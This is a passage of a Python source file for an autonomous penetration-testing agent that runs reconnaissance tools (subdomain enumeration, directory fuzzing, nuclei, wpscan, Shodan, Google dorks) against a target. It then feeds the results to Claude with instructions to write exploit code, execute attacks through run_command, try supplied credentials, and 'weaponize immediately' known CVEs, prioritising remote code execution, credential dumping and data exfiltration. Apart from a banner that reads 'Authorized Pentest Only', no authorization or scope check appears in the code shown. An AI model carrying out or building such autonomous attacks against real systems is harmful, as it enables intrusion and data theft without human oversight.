            "https://api.shodan.io/shodan/host/search",
            params={"key": SHODAN_API_KEY, "query": f"hostname:{domain}", "minify": True},
            timeout=20, verify=False,
        )
        if r2.status_code == 200:
            data = r2.json()
            results["total"] = data.get("total", 0)
            for match in data.get("matches", [])[:20]:
                results["hosts"].append({
                    "ip":      match.get("ip_str", ""),
                    "port":    match.get("port"),
                    "org":     match.get("org", ""),
                    "vulns":   list(match.get("vulns", {}).keys()),
                    "product": match.get("product", ""),
                    "version": match.get("version", ""),
                    "os":      match.get("os", ""),
                    "banner":  (match.get("data") or "")[:200],
                })

        # Deep-lookup each resolved IP
        host_details = []
        for ip in (ips or [])[:5]:
            detail = shodan_host_lookup(ip)
            if "error" not in detail:
                host_details.append(detail)
        results["resolved_ips"] = ips
        results["ip_details"]   = host_details
    except Exception as e:
        results["error"] = str(e)
    return results


# ─── Google Dorking ───────────────────────────────────────────────────────────
GOOGLE_DORKS = [
    'site:{domain} ext:php inurl:?',
    'site:{domain} ext:asp OR ext:aspx OR ext:jsp',
    'site:{domain} inurl:admin OR inurl:login OR inurl:dashboard',
    'site:{domain} inurl:upload OR inurl:file OR inurl:attachment',
    'site:{domain} inurl:api OR inurl:v1 OR inurl:v2',
    'site:{domain} inurl:backup OR inurl:db OR inurl:sql',
    'site:{domain} filetype:pdf OR filetype:doc OR filetype:xls',
    'site:{domain} inurl:.git OR inurl:.env OR inurl:config',
    'site:{domain} "index of" OR "directory listing"',
    'site:{domain} inurl:redirect OR inurl:return OR inurl:next',
    'site:{domain} intitle:"error" OR intitle:"exception" OR intitle:"warning"',
    'site:{domain} inurl:debug OR inurl:test OR inurl:staging OR inurl:dev',
    'site:{domain} "sql syntax" OR "mysql error" OR "ORA-" OR "pg_query"',
    'site:{domain} inurl:swagger OR inurl:openapi OR inurl:api-docs',
    'site:{domain} "powered by" OR "built with" OR "running on"',
]

def google_dork_search(domain: str) -> list:
    """
    Run Google dork queries via SerpAPI or scrape directly.
    Returns list of {dork, url, title, snippet} results.
    """
    results = []
    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
        )
    }
    for dork_tpl in GOOGLE_DORKS:
        dork = dork_tpl.format(domain=domain)
        try:
            # Use Google Search directly (no API key needed)
            r = requests.get(
                "https://www.google.com/search",
                params={"q": dork, "num": 5},
                headers=headers,
                timeout=15, verify=False,
            )
            if r.status_code == 429:
                log(c("  [dork] Google rate-limited — backing off 10s", "yellow"))
                time.sleep(10)
                continue
            # Extract result URLs from Google HTML
            urls = re.findall(r'/url\?q=(https?://[^&"]+)', r.text)
            for u in urls[:3]:
                u = requests.utils.unquote(u)
                if domain in u and "google.com" not in u:
                    results.append({"dork": dork, "url": u})
            time.sleep(2)  # polite delay to avoid blocks
        except Exception:
            continue
    return results


# ─── Recon Compiler + Briefing Builder ───────────────────────────────────────
def run_full_local_recon(target_url: str, extra_targets: list = None,
                          tool_status: dict = None) -> dict:
    """
    Run all local tools against target(s). Returns structured recon dict.
    Zero API cost. Runs tools in parallel where possible.
    """
    parsed  = urlparse(target_url)
    domain  = parsed.netloc or parsed.path
    domain  = domain.split(":")[0]
    scheme  = parsed.scheme or "https"
    targets = [target_url] + (extra_targets or [])

    log(c("\n[LOCAL RECON] Starting API-free intelligence gathering...", "cyan"))
    recon = {
        "target":      target_url,
        "domain":      domain,
        "all_targets": targets,
        "subdomains":  [],
        "live_hosts":  [],
        "ports":       {},
        "http_probe":  [],
        "tech":        {},
        "waf":         {},
        "paths":       [],
        "nuclei":      [],
        "wordpress":   {},
        "sqlmap":      {},
        "screenshots": [],
        "shodan":      {},
        "google_dorks": [],
        "tool_status": tool_status or {},
    }

    wordlist = get_wordlist()

    # ── [0] Validate provided targets (dnsx + httpx) ──────────────────────
    log(c("  [0/9] Validating provided targets (dnsx + httpx)...", "white"))
    raw_hosts = list(dict.fromkeys(
        urlparse(u if "://" in u else "http://" + u).netloc.split(":")[0]
        for u in targets
    ))
    validated_hosts = set(local_dnsx(raw_hosts)) if raw_hosts and _cmd_exists("dnsx") else set(raw_hosts)
    if validated_hosts:
        targets = [u for u in targets
                   if urlparse(u if "://" in u else "http://" + u).netloc.split(":")[0]
                   in validated_hosts]
    dead = len(raw_hosts) - len(validated_hosts)
    log(f"     {len(raw_hosts)} provided  →  {len(validated_hosts)} DNS-live"
        f"  ({dead} dead/filtered)")

    # Quick httpx validation on the provided targets
    if _cmd_exists("httpx"):
        http_alive = {r.get("url", r.get("input", "")).rstrip("/")
                      for r in local_httpx(targets)}
        if http_alive:
            targets = [u for u in targets if u.rstrip("/") in http_alive
                       or u.rstrip("/").replace("http://","https://") in http_alive
                       or u.rstrip("/").replace("https://","http://") in http_alive]
        log(f"     {len(http_alive)} HTTP-alive targets confirmed")

    if not targets:
        targets = [target_url]  # fallback: keep original if all filtered
        log(c("     [!] All targets filtered — keeping original, proceeding", "yellow"))

    # ── [1/9] Subdomain Enumeration (subfinder + amass + crt.sh, parallel) ─
    log(c("  [1/9] Subdomain enumeration (subfinder + amass + crt.sh)...", "white"))
    with ThreadPoolExecutor(max_workers=3) as ex:
        sf_fut  = ex.submit(local_subfinder, domain)
        am_fut  = ex.submit(local_amass, domain)
        crt_fut = ex.submit(_enum_via_crtsh, domain)
        subs     = sf_fut.result()
        am_subs  = am_fut.result()
        crt_subs = crt_fut.result()
    all_subs = list(dict.fromkeys(subs + am_subs + crt_subs))
    recon["subdomains"] = all_subs
    log(f"     subfinder:{len(subs)}  amass:{len(am_subs)}  crt.sh:{len(crt_subs)}  "
        f"total:{len(all_subs)} unique")

    # ── [2/9] DNS + HTTP Validation of Discovered Subdomains ─────────────
    log(c("  [2/9] DNS + HTTP validation of discovered subdomains...", "white"))
    live_subs = local_dnsx(all_subs) if all_subs else []
    recon["live_hosts"] = live_subs
    log(f"     {len(all_subs)} enumerated  →  {len(live_subs)} DNS-live")

    # Expand target list with live subdomains, probe with httpx
    all_urls = list(dict.fromkeys(
        targets + [f"{scheme}://{s}" for s in live_subs if s not in targets]
    ))[:30]
    recon["http_probe"] = local_httpx(all_urls)
    http_alive_urls = {r.get("url", r.get("input", "")).rstrip("/") for r in recon["http_probe"]}
    if http_alive_urls:
        confirmed = [u for u in all_urls
                     if u.rstrip("/") in http_alive_urls
                     or u.rstrip("/").replace("http://", "https://") in http_alive_urls
                     or u.rstrip("/").replace("https://", "http://") in http_alive_urls]
        if confirmed:
            all_urls = confirmed
    recon["all_targets"] = all_urls
    log(f"     {len(recon['http_probe'])} HTTP responses  |  {len(all_urls)} live URLs for scanning")

    # ── Tech + WAF (parallel) ──────────────────────────────────────────────
    log(c("  [3/9] Tech fingerprint + WAF detection...", "white"))
    with ThreadPoolExecutor(max_workers=10) as ex:
        tech_futs = {ex.submit(local_whatweb, u): u for u in all_urls[:10]}
        waf_futs  = {ex.submit(local_wafw00f, u): u for u in all_urls[:10]}
        for f, u in tech_futs.items():
            try: recon["tech"][u] = f.result()
            except Exception: pass
        for f, u in waf_futs.items():
            try: recon["waf"][u] = f.result()
            except Exception: pass

    # ── Directory Discovery (parallel, one ffuf per URL) ──────────────────
    log(c("  [4/9] Directory/file discovery (ffuf)...", "white"))
    all_paths = []
    with ThreadPoolExecutor(max_workers=5) as ex:
        fuzz_futs = {ex.submit(local_ffuf, u, wordlist, ".php,.asp,.aspx,.jsp,.txt,.bak,.zip"): u
                     for u in all_urls[:8]}
        for f in fuzz_futs:
            try: all_paths.extend(f.result())
            except Exception: pass
    recon["paths"] = all_paths
    log(f"     {len(all_paths)} paths found")

    # ── Nuclei CVE/Misconfiguration Scan ──────────────────────────────────
    log(c("  [5/9] Nuclei scan (CVE + misconfigs)...", "white"))
    update_nuclei_templates()
    recon["nuclei"] = local_nuclei(all_urls[:15], fast=True)
    log(f"     {len(recon['nuclei'])} nuclei findings")

    # ── WordPress Check ────────────────────────────────────────────────────
    log(c("  [6/9] WordPress check...", "white"))
    wp_targets = [u for u in all_urls if "wp" in recon.get("tech", {}).get(u, "").lower()
                  or any(p.get("url","").find("wp-") > 0 for p in recon["paths"])]
    if not wp_targets:
        wp_targets = all_urls[:3]  # check anyway
    with ThreadPoolExecutor(max_workers=3) as ex:
        wp_futs = {ex.submit(local_wpscan, u): u for u in wp_targets[:3]}
        for f, u in wp_futs.items():
            try:
                r = f.result()
                if r and "WordPress" in r:
                    recon["wordpress"][u] = r[:3000]
            except Exception: pass

    # ── Screenshots ────────────────────────────────────────────────────────
    log(c("  [7/9] Screenshots (gowitness)...", "white"))
    recon["screenshots"] = local_screenshots(all_urls[:10])
    log(f"     {len(recon['screenshots'])} screenshots")

    # ── Shodan OSINT ───────────────────────────────────────────────────────
    log(c("  [8/9] Shodan OSINT...", "white"))
    if SHODAN_API_KEY:
        recon["shodan"] = shodan_domain_search(domain)
        vulns = []
        for hd in recon["shodan"].get("ip_details", []):
            vulns.extend(hd.get("vulns", []))
        log(f"     shodan hosts:{recon['shodan'].get('total',0)}  CVEs:{len(vulns)}")
    else:
        log(c("     SHODAN_API_KEY not set — skipping (export SHODAN_API_KEY=<key>)", "dim"))

    # ── Google Dorking ─────────────────────────────────────────────────────
    log(c("  [9/9] Google dorking...", "white"))
    recon["google_dorks"] = google_dork_search(domain)
    log(f"     {len(recon['google_dorks'])} dork results")

    log(c("[LOCAL RECON] Complete. Building briefing for Claude...\n", "cyan"))
    return recon


def build_briefing(recon: dict) -> str:
    """
    Compile local recon results into a dense, structured briefing for Claude.
    This is the single input that replaces dozens of individual API calls.
    """
    lines = [
        f"=== RED TEAM RECON BRIEFING ===",
        f"Primary target : {recon['target']}",
        f"Domain         : {recon['domain']}",
        f"Scan time      : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        "",
    ]

    # Tool availability
    if recon.get("tool_status"):
        ok   = [t for t, s in recon["tool_status"].items() if s in ("ok", "installed")]
        miss = [t for t, s in recon["tool_status"].items() if s == "missing"]
        lines.append(f"Tools available: {', '.join(ok)}")
        if miss:
            lines.append(f"Tools missing  : {', '.join(miss)} (results will be partial)")
        lines.append("")

    # Subdomains
    if recon["subdomains"]:
        lines.append(f"=== SUBDOMAINS ({len(recon['subdomains'])} found, {len(recon['live_hosts'])} live) ===")
        for s in recon["live_hosts"][:30]:
            lines.append(f"  LIVE: {s}")
        lines.append("")

    # Open ports
    if recon["ports"] and "error" not in recon["ports"]:
        lines.append("=== OPEN PORTS ===")
        for host, ports in recon["ports"].items():
            if isinstance(ports, dict) and ports:
                for port, svc in ports.items():
                    lines.append(f"  {host}:{port} — {svc}")
        lines.append("")

    # HTTP probe results
    if recon["http_probe"]:
        lines.append("=== HTTP PROBE ===")
        for r in recon["http_probe"]:
            url    = r.get("url", r.get("input", ""))
            status = r.get("status-code", r.get("status", "?"))
            title  = r.get("title", "")
            techs  = r.get("tech", [])
            length = r.get("content-length", r.get("length", ""))
            tech_str = ", ".join(techs) if isinstance(techs, list) else str(techs)
            lines.append(f"  {status} {url} [{length}] title='{title}' tech={tech_str}")
        lines.append("")

    # Tech fingerprinting
    tech_seen = set()
    lines.append("=== TECHNOLOGY FINGERPRINT ===")
    for url, out in recon["tech"].items():
        if out and out not in tech_seen:
            lines.append(f"  {url}: {out[:300]}")
            tech_seen.add(out)
    lines.append("")

    # WAF
    waf_seen = set()
    lines.append("=== WAF DETECTION ===")
    for url, out in recon["waf"].items():
        if out and out not in waf_seen:
            lines.append(f"  {url}: {out[:200]}")
            waf_seen.add(out)
    lines.append("")

    # Discovered paths
    if recon["paths"]:
        lines.append(f"=== DISCOVERED PATHS ({len(recon['paths'])}) ===")
        # Group by status
        by_status: dict = {}
        for p in recon["paths"]:
            s = str(p.get("status", "?"))
            by_status.setdefault(s, []).append(p.get("url", ""))
        for status in sorted(by_status):
            for url in by_status[status][:20]:
                lines.append(f"  {status} {url}")
        lines.append("")

    # Nuclei findings
    if recon["nuclei"]:
        lines.append(f"=== NUCLEI FINDINGS ({len(recon['nuclei'])}) ===")
        for n in sorted(recon["nuclei"], key=lambda x: {"critical":0,"high":1,"medium":2}.get(x.get("severity",""),3)):
            lines.append(f"  [{n['severity'].upper()}] {n['name']} → {n['url']}")
            if n.get("detail"):
                lines.append(f"         detail: {n['detail']}")
        lines.append("")

    # WordPress
    for url, wp in recon.get("wordpress", {}).items():
        if wp:
            lines.append(f"=== WORDPRESS: {url} ===")
            lines.append(wp[:2000])
            lines.append("")

    # Shodan
    shodan = recon.get("shodan", {})
    if shodan and "error" not in shodan:
        lines.append(f"=== SHODAN OSINT ({shodan.get('total', 0)} hosts) ===")
        for ip_detail in shodan.get("ip_details", []):
            lines.append(f"  IP: {ip_detail['ip']}  org={ip_detail.get('org','')}  asn={ip_detail.get('asn','')}  os={ip_detail.get('os','')}")
            lines.append(f"    ports: {ip_detail.get('ports', [])}")
            lines.append(f"    hostnames: {ip_detail.get('hostnames', [])}")
            if ip_detail.get("vulns"):
                lines.append(f"    KNOWN CVEs: {ip_detail['vulns']}")
                for cve in ip_detail["vulns"]:
                    lines.append(f"      !! {cve} — look up exploit on exploit-db / PoC in the wild; weaponize immediately")
            if ip_detail.get("tags"):
                lines.append(f"    tags: {ip_detail['tags']}")
            for banner in ip_detail.get("banners", [])[:5]:
                lines.append(f"    :{banner['port']}/{banner['proto']} {banner.get('product','')} {banner.get('version','')} CPE:{banner.get('cpe','')}")
                if banner.get("banner"):
                    lines.append(f"      banner: {banner['banner'][:200]}")
        for host in shodan.get("hosts", [])[:15]:
            if host not in [d.get("ip") for d in shodan.get("ip_details", [])]:
                lines.append(f"  host:{host['ip']}  port:{host['port']}  org:{host.get('org','')}  vulns:{host.get('vulns',[])}  {host.get('product','')} {host.get('version','')}")
        lines.append("")

    # Google dorks
    if recon.get("google_dorks"):
        lines.append(f"=== GOOGLE DORK RESULTS ({len(recon['google_dorks'])}) ===")
        for r in recon["google_dorks"][:30]:
            lines.append(f"  [{r.get('dork','?').split(' ')[0]}]  {r.get('url','')}")
        lines.append("")

    lines += [
        "=== YOUR TASK ===",
        "You have complete recon data above. Now:",
        "1. Identify ALL exploitable vectors (prioritize by RCE potential)",
        "2. For each vector: specify exact commands to run / payloads to try",
        "3. Write custom exploit code where standard tools won't work",
        "4. Think like a senior red teamer — chain findings, don't just list them",
        "5. Use run_command to execute attacks. Use write_file to create exploit scripts.",
        "6. save_finding for every confirmed vulnerability.",
        "7. generate_poc after every CRITICAL/HIGH finding.",
        "",
        "Attack priority: RCE > cred dump > auth bypass > data exfil",
        "Be specific — exact URLs, exact payloads, exact commands.",
    ]

    return "\n".join(lines)

# ─── Write-File Tool (for Claude to create exploit scripts) ───────────────────
def tool_write_file(path: str, content: str, mode: str = "w") -> dict:
    """Write content to a local file. Used by Claude to save exploit scripts."""
    try:
        full_path = path if os.path.isabs(path) else os.path.join(
            os.path.dirname(os.path.abspath(__file__)), path
        )
        os.makedirs(os.path.dirname(full_path) or ".", exist_ok=True)
        with open(full_path, mode, encoding="utf-8") as f:
            f.write(content)
        # Make executable if it's a script
        if full_path.endswith((".sh", ".py", ".rb", ".pl")):
            os.chmod(full_path, 0o755)
        return {"ok": True, "path": full_path, "size": len(content)}
    except Exception as e:
        return {"error": str(e)}

# ─── History Compression ──────────────────────────────────────────────────────
def _block_to_dict(block) -> dict:
    """Convert SDK content block object to plain dict."""
    if isinstance(block, dict):
        return block
    if hasattr(block, "type"):
        if block.type == "text":
            return {"type": "text", "text": getattr(block, "text", "")}
        if block.type == "tool_use":
            return {"type": "tool_use", "id": block.id, "name": block.name, "input": block.input}
    return {}


def _summarize_tool_result(content_str: str) -> str:
    try:
        d = json.loads(content_str)
        if "count" in d and "results" in d:
            hits = [
                f"{r.get('url','?').split('/')[-1] or '/'}→{r.get('status','?')}"
                for r in d["results"][:8] if "error" not in r
            ]
            return f"[scan] {d['count']} probed. Notable: {hits}"
        if "status" in d:
            return (f"[http] {d['status']} {d.get('url','?')} "
                    f"len={d.get('length',0)} title={str(d.get('title',''))[:50]}")
        if "stdout" in d:
            return f"[cmd] rc={d.get('returncode')} {d['stdout'][:120]}"
        if "saved" in d:
            return f"[finding saved id={d.get('finding_id')}]"
        if "ok" in d:
            return "[context noted]"
        if "error" in d:
            return f"[error] {d['error'][:80]}"
    except Exception:
        pass
    return str(content_str)[:120]


def compress_history(messages: list) -> list:
    """Replace old tool results with 1-line summaries to save tokens."""
    turn_indices = [i for i, m in enumerate(messages) if m.get("role") == "assistant"]
    if len(turn_indices) <= KEEP_RECENT:
        return messages

    compress_before = turn_indices[-KEEP_RECENT]
    compressed = []

    for i, msg in enumerate(messages):
        if i >= compress_before:
            compressed.append(msg)
            continue

        role = msg.get("role")

        if role == "user" and isinstance(msg.get("content"), list):
            new_content = []
            for item in msg["content"]:
                if isinstance(item, dict) and item.get("type") == "tool_result":
                    summary = _summarize_tool_result(item.get("content", ""))
                    new_content.append({
                        "type": "tool_result",
                        "tool_use_id": item["tool_use_id"],
                        "content": summary,
                    })
                else:
                    new_content.append(item)
            compressed.append({**msg, "content": new_content})

        elif role == "assistant" and isinstance(msg.get("content"), list):
            new_content = []
            for block in msg["content"]:
                d = _block_to_dict(block)
                if d.get("type") == "text":
                    new_content.append({"type": "text", "text": d.get("text", "")[:80] + "…"})
                elif d.get("type") == "tool_use":
                    new_content.append(d)
            compressed.append({**msg, "content": new_content})

        else:
            compressed.append(msg)

    return compressed

# ─── Attack Tracker ───────────────────────────────────────────────────────────
_tried: set = set()   # tracks (tool, key) pairs to avoid exact repeats

def already_tried(tool: str, key: str) -> bool:
    sig = f"{tool}::{key[:120]}"
    if sig in _tried:
        return True
    _tried.add(sig)
    return False

# ─── HTML Report Generator ───────────────────────────────────────────────────
def generate_html_report(target_url: str, duration_s: int, iterations: int,
                          tool_calls: int, cost_usd: float,
                          in_tok: int, out_tok: int, report_path: str):
    if not findings:
        return
    html_path = report_path.replace(".json", ".html")
    sev_badge = {"CRITICAL":"#e74c3c","HIGH":"#e67e22","MEDIUM":"#f39c12","LOW":"#27ae60","INFO":"#3498db"}

    rows = ""
    for f in findings:
        col = sev_badge.get(f["severity"], "#999")
        poc = tool_generate_poc(f["id"])
        rows += f"""
        <tr>
          <td><span style="background:{col};color:#fff;padding:2px 8px;border-radius:4px;font-weight:bold">{f['severity']}</span></td>
          <td><b>{f['vuln_type']}</b></td>
          <td style="word-break:break-all">{f['url']}</td>
          <td>{f['description'][:200]}</td>
          <td><pre style="font-size:11px;background:#1e1e1e;color:#d4d4d4;padding:6px;border-radius:4px;overflow:auto">{poc.get('curl_poc','')}\n\n{poc.get('python_poc','')}</pre></td>
          <td style="color:#aaa;font-size:12px">{f['rce_path'][:300]}</td>
        </tr>"""

    by_sev = {"CRITICAL":0,"HIGH":0,"MEDIUM":0,"LOW":0,"INFO":0}
    for f in findings:
        by_sev[f["severity"]] += 1

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Red Team Report — {target_url}</title>
<style>
  body{{font-family:'Segoe UI',sans-serif;background:#0d1117;color:#c9d1d9;margin:0;padding:20px}}
  h1{{color:#58a6ff}} h2{{color:#79c0ff;border-bottom:1px solid #30363d;padding-bottom:6px}}
  .banner{{background:#161b22;border:1px solid #30363d;border-radius:8px;padding:16px;margin-bottom:20px}}
  .stats{{display:flex;gap:20px;flex-wrap:wrap;margin:12px 0}}
  .stat{{background:#21262d;border-radius:6px;padding:10px 18px;text-align:center}}
  .stat .val{{font-size:24px;font-weight:bold;color:#58a6ff}}
  .stat .lbl{{font-size:12px;color:#8b949e}}
  table{{width:100%;border-collapse:collapse;margin-top:12px}}
  th{{background:#161b22;color:#8b949e;text-align:left;padding:8px 12px;font-size:13px}}
  td{{padding:8px 12px;border-bottom:1px solid #21262d;vertical-align:top;font-size:13px}}
  tr:hover td{{background:#161b22}}
  pre{{margin:0;white-space:pre-wrap;word-break:break-all}}
  .critical{{color:#f85149}} .high{{color:#e3b341}} .medium{{color:#f0883e}}
</style>
</head>
<body>
<h1>Red Team Assessment Report</h1>
<div class="banner">
  <b>Target:</b> {target_url}<br>
  <b>Date:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}<br>
  <b>Duration:</b> {duration_s}s &nbsp;|&nbsp; <b>Iterations:</b> {iterations} &nbsp;|&nbsp;
  <b>Tool calls:</b> {tool_calls} &nbsp;|&nbsp; <b>API cost:</b> ${cost_usd:.4f} USD &nbsp;|&nbsp;
  <b>Tokens:</b> {in_tok:,} in / {out_tok:,} out
</div>
<div class="stats">
  {"".join(f'<div class="stat"><div class="val" style="color:{sev_badge[s]}">{by_sev[s]}</div><div class="lbl">{s}</div></div>' for s in ['CRITICAL','HIGH','MEDIUM','LOW','INFO'])}
  <div class="stat"><div class="val">{len(findings)}</div><div class="lbl">TOTAL</div></div>
</div>
<h2>Findings</h2>
<table>
  <tr><th>Severity</th><th>Type</th><th>URL</th><th>Description</th><th>PoC</th><th>RCE Path</th></tr>
  {rows}
</table>
</body></html>"""

    with open(html_path, "w", encoding="utf-8") as fh:
        fh.write(html)
    log(c(f"[*] HTML report → {html_path}", "cyan"))

# ─── Agent Loop ───────────────────────────────────────────────────────────────
def run_agent(target_url: str, creds: list = None) -> tuple:
    """Run agent against one target. Returns (in_tok, out_tok, cost_usd)."""
    global _session_in_tok, _session_out_tok

    if not target_url.startswith(("http://", "https://")):
        target_url = "http://" + target_url
    parsed = urlparse(target_url)

    client = anthropic.Anthropic()
    run_in_tok = run_out_tok = 0
    _tried.clear()   # reset attack dedup tracker per target

    log(c("═" * 70, "cyan"))
    log(c("  RED TEAM AGENT v3  —  Authorized Pentest Only", "cyan"))
    log(c(f"  Target  : {target_url}", "cyan"))
    log(c(f"  Started : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", "cyan"))
    log(c(f"  Model   : {MODEL}", "cyan"))
    log(c(f"  Tools   : {len(TOOLS)} available", "cyan"))
    if creds:
        log(c(f"  Creds   : {len(creds)} pair(s) provided", "cyan"))
    log(c("═" * 70, "cyan"))

    # ── Pre-scan login attempt ──────────────────────────────────────────────
    logged_in = False
    if creds:
        logged_in = try_all_creds(target_url, creds)
        if logged_in:
            tool_note_context("strategy", "authenticated — attack authenticated surface first")

    auth_note = ""
    if logged_in:
        auth_note = "\n\nIMPORTANT: You are AUTHENTICATED. The session already has valid cookies. Prioritize the authenticated attack surface — upload forms, admin panels, user-specific endpoints, settings pages. Attack everything you now have access to."
    elif creds:
        auth_note = "\n\nNote: Login was attempted but failed. Continue unauthenticated; also try auth bypass techniques."

    # ── Phase 1: Local recon (ZERO API cost) ─────────────────────────────────
    log(c("\n[*] Phase 1: API-free local reconnaissance (no API cost)...", "cyan"))
    tool_status = ensure_tools()
    ok_tools   = [t for t, s in tool_status.items() if s in ("ok", "installed")]
    miss_tools = [t for t, s in tool_status.items() if s == "missing"]
    log(c(f"    Tools ready  : {', '.join(ok_tools) or 'none'}", "green"))
    if miss_tools:
        log(c(f"    Tools missing: {', '.join(miss_tools)}", "yellow"))

    recon    = run_full_local_recon(target_url, tool_status=tool_status)
    briefing = build_briefing(recon)

    # ── Phase 2: Claude API with full context from first message ─────────────
    log(c("\n[*] Phase 2: Claude decision engine (API calls start here)...", "cyan"))
    messages = [{
        "role": "user",
        "content": briefing + auth_note,
    }]

    tool_calls_total = 0
    iteration = 0

    for iteration in range(1, MAX_ITERATIONS + 1):
        # Inject current intel as a dynamic system addendum
        intel = state_summary()
        system = SYSTEM_PROMPT + (f"\n\nCURRENT INTEL (auto-updated):\n{intel}" if intel else "")

        # Compress old history every COMPRESS_AFTER turns
        if iteration > COMPRESS_AFTER and iteration % COMPRESS_AFTER == 0:
            before = len(json.dumps([m for m in messages if isinstance(m.get("content"), str)
                                     or isinstance(m.get("content"), list)], default=str))
            messages = compress_history(messages)
            log(c(f"  [turn {iteration}: history compressed]", "dim"))

        try:
            response = client.messages.create(
                model=MODEL,
                max_tokens=MAX_TOKENS,
                system=system,
                tools=TOOLS,
                messages=messages,
            )
        except anthropic.APIStatusError as e:
            log(f"\n[!] API error {e.status_code}: {e.message}")
            break
        except Exception as e:
            log(f"\n[!] Error: {e}")
            break

        # Track tokens
        if hasattr(response, "usage"):
            run_in_tok  += response.usage.input_tokens
            run_out_tok += response.usage.output_tokens
            _session_in_tok  += response.usage.input_tokens
            _session_out_tok += response.usage.output_tokens

        # Print agent reasoning
        for block in response.content:
            if hasattr(block, "text") and block.text:
                log(f"\n{c(f'[{iteration}]', 'white')} {block.text[:500]}")

        # Periodic cost display
        if iteration % 10 == 0:
            log(c(f"  [cost so far: {cost_str(run_in_tok, run_out_tok)}]", "dim"))

        if response.stop_reason == "end_turn":
            log(c(f"\n[*] Done — {iteration} turns | {tool_calls_total} tool calls | "
                  f"{cost_str(run_in_tok, run_out_tok)}", "cyan"))
            break

        if response.stop_reason == "max_tokens":
            # Hit output limit mid-reasoning — continue the loop
            messages.append({"role": "assistant", "content": response.content})
            messages.append({"role": "user", "content": "Continue."})
            continue

        if response.stop_reason != "tool_use":
            log(f"\n[*] Stop reason: {response.stop_reason}")
            break

        # Execute all tool calls
        tool_results = []
        for block in response.content:
            if block.type != "tool_use":
                continue
            tool_calls_total += 1
            inp_str = json.dumps(block.input, ensure_ascii=False)
            log(f"\n  {c(f'[{block.name}]', 'yellow')} {inp_str[:280]}")
            result = dispatch(block.name, block.input)
            res_str = json.dumps(result, ensure_ascii=False)
            log(f"  {c('[→]', 'green')} {res_str[:320]}")
            tool_results.append({
                "type": "tool_result",
                "tool_use_id": block.id,
                "content": json.dumps(result, ensure_ascii=False),
            })

        messages.append({"role": "assistant", "content": response.content})
        messages.append({"role": "user",      "content": tool_results})

    # ─── Final Report ─────────────────────────────────────────────────────────
    elapsed = (datetime.now() - start_time).total_seconds()
    run_cost = (run_in_tok * INPUT_COST_PER_M + run_out_tok * OUTPUT_COST_PER_M) / 1_000_000

    log(f"\n{c('═' * 70, 'cyan')}")
    log(c("  ASSESSMENT COMPLETE", "cyan"))
    log(c(f"  Duration  : {elapsed:.0f}s   Iterations: {iteration}   Tool calls: {tool_calls_total}", "cyan"))
    log(c(f"  Tokens    : {run_in_tok:,} input / {run_out_tok:,} output", "cyan"))
    log(c(f"  Cost      : ${run_cost:.4f} USD (this target)", "cyan"))
    log(c("═" * 70, "cyan"))

    if findings:
        by_sev = {"CRITICAL": [], "HIGH": [], "MEDIUM": [], "LOW": [], "INFO": []}
        for f in findings:
            by_sev[f["severity"]].append(f)
        log(f"\n  Findings: {len(findings)} — "
            f"CRITICAL:{len(by_sev['CRITICAL'])} HIGH:{len(by_sev['HIGH'])} "
            f"MEDIUM:{len(by_sev['MEDIUM'])} LOW:{len(by_sev['LOW'])}\n")
        for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
            for f in by_sev[sev]:
                col = SEV_COLOR.get(sev, "cyan")
                log(f"  {c(f'[{sev}]', col)} {f['vuln_type']}  →  {f['url']}")
                log(f"         {f['description'][:120]}")
                log(f"         RCE : {f['rce_path'][:120]}\n")
    else:
        log("  No findings recorded.\n")

    # Save JSON report
    hostname = (parsed.netloc or "target").replace(":", "_")
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    report_path = os.path.join(
        os.path.dirname(os.path.abspath(__file__)),
        f"report_{hostname}_{ts}.json"
    )
    with open(report_path, "w", encoding="utf-8") as fh:
        json.dump({
            "target":      target_url,
            "timestamp":   datetime.now().isoformat(),
            "model":       MODEL,
            "duration_s":  int(elapsed),
            "iterations":  iteration,
            "tool_calls":  tool_calls_total,
            "tokens_in":   run_in_tok,
            "tokens_out":  run_out_tok,
            "cost_usd":    round(run_cost, 6),
            "agent_state": _state,
            "findings":    findings,
        }, fh, indent=2, ensure_ascii=False)
    log(c(f"[*] Report → {report_path}", "cyan"))

    generate_html_report(target_url, int(elapsed), iteration, tool_calls_total,
                          run_cost, run_in_tok, run_out_tok, report_path)

    return run_in_tok, run_out_tok, run_cost

# ─── Background Launcher ──────────────────────────────────────────────────────
def launch_background(target_url: str, log_file: str):
    cmd = [sys.executable, os.path.abspath(__file__), target_url, "--log", log_file]
    kw = {
        "stdout": open(log_file, "w"),
        "stderr": subprocess.STDOUT,
        "stdin":  subprocess.DEVNULL,
    }
    if sys.platform == "win32":
        kw["creationflags"] = subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP
    else:
        kw["start_new_session"] = True
    proc = subprocess.Popen(cmd, **kw)
    watch = (f"Get-Content '{log_file}' -Wait"
             if sys.platform == "win32" else f"tail -f {log_file}")
    log(c("═" * 60, "cyan"))
    log(c(f"  PID    : {proc.pid}", "cyan"))
    log(c(f"  Target : {target_url}", "cyan"))
    log(c(f"  Log    : {log_file}", "cyan"))
    log(c(f"  Watch  : {watch}", "cyan"))
    log(c("═" * 60, "cyan"))

# ─── Signal Handler ───────────────────────────────────────────────────────────
def _sighandler(sig, frame):
    cost = (_session_in_tok * INPUT_COST_PER_M + _session_out_tok * OUTPUT_COST_PER_M) / 1_000_000
    log(c(f"\n[!] Interrupted — cost incurred: ${cost:.4f} USD", "yellow"))
    if findings:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            f"report_partial_{ts}.json")
        with open(path, "w") as fh:
            json.dump({"findings": findings, "partial": True,
                       "cost_usd": round(cost, 6)}, fh, indent=2)
        log(c(f"    Saved → {path}", "cyan"))
    sys.exit(0)

signal.signal(signal.SIGINT, _sighandler)
if hasattr(signal, "SIGTERM"):
    signal.signal(signal.SIGTERM, _sighandler)

# ─── Entry Point ──────────────────────────────────────────────────────────────
if __name__ == "__main__":
